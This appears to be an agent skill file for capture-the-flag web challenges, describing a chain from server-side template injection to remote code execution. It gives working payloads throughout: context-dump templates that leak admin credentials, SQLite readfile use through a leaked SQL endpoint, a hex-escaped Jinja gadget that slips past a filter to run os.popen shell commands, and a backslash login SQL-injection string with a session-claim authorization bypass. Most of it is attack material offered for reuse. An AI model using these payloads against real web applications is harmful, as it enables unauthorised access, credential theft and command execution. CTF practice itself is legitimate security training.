---
name: ctf-web-ssti-context-leak
description: Use when SSTI leaks internal credentials or a DB endpoint.
---
# SSTI -> Context Dump -> Internal DB / SQL read

Proven on: CNCC KylianDictator (Tera), YamalBio (GraphQL).

## Verify SSTI
Reflect input unescaped into a template:
`/decrees?q={{7*7}}` rendering **49** proves server-side template injection
(Tera/Jinja/etc.).

## Leak the internal credentials
Dump the whole template context: `?q={{__tera_context}}` (or `{{config}}`,
`{% debug %}`) prints app config including `internal_services` admin creds and
the real backend URL — even when the public front is a different service/stack.

## Abuse the leaked backend
- PocketBase/Admin backends may expose a superuser-only SQL endpoint
  (`/api/sql`) running raw SQLite; use `readfile('flag.txt')` (SQLite) to read
  the flag straight off disk.
- For GraphQL apps, hidden mutations (`submitBio`/`commitBio`) reveal the
  export; introspect `/graphql` for privileged mutations.

## SSTI -> RCE through a naive WAF (hex-escape + attr())
When the sink is `render_template_string` but a filter rejects `_`, `__init__`, `.popen(`,
`.read(` (and often the literal `flag`), do not give up: Jinja string literals accept escapes
the filter never sees, and `attr()` takes the name as a string. This gadget contains no
underscore, no dot-call and no blocked word (FlagYard "BlogHub", verified live):

```jinja
{{cycler|attr("\x5f\x5finit\x5f\x5f")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("os")|attr("\x70open")("env")|attr("\x72ead")()}}
```

`\x5f`→`_`, `\x70open`→`popen`, `\x72ead`→`read`. Swap `"env"` for any shell command
(`"id"`, `"env | grep DYN"`, `"ls -la /app"`). Notes from the live case:

- **Read the environment, not a file**, when the response is the only channel: the flag was in
  `DYN_FLAG`, and the WAF blocked any request containing the token `flag` (case-insensitive) —
  `printenv DYN_FLAG` and `cat /app/fla[g].txt` came back empty while `env | grep DYN` returned
  `DYN_FLAG=FlagY{...}`. Vary the command until one shape slips through.
- Prove the RCE with ordinary system output first (`id`, `uname -a`, `ls -la /app`) so a
  flag-shaped string can't be a fixture.
- Instance flags are per-instance even when the instance itself is persistent for the run —
  re-read the flag instead of quoting a public writeup's value.

## Entry chain that typically reaches the sink
Do not assume you need real credentials for the admin page that hosts the template editor. A
common three-link chain (BlogHub, verified live):

1. **Backslash login SQLi break-out** — post `username=\` and put the injection in the *password*
   field: `password= OR 1=1 ORDER BY id LIMIT 1#`. MySQL treats the trailing `\` as escaping the
   closing quote of the username literal, so the password value becomes live SQL and the result
   row is pinned to the seeded admin (`id=1`).
2. **Session-claim authorization bypass** — the app stores the *raw posted* username in the
   session together with `is_admin:true`, and the admin nav/UI renders off that claim while the
   stricter `/admin` gate (comparing against the real admin username) still rejects. Look for the
   privileged UI appearing without passing the strict gate.
3. **The sink** — the admin "create" form feeds `render_template_string` (confirm with `{{7*7}}` → 49).

## When to suspect
- A webapp whose query param is rendered back (search/decree/news).
- The backend (FastAPI/PocketBase) is separate from the public proxy; portscan / `openapi.json` shows it.
- A login form plus any staff/admin "create" page that renders user input.

## Pitfall
- A thin PHP/nginx proxy may hide the real stack — the SSTI leaks where it
  actually computes (Go/Rust/Node).
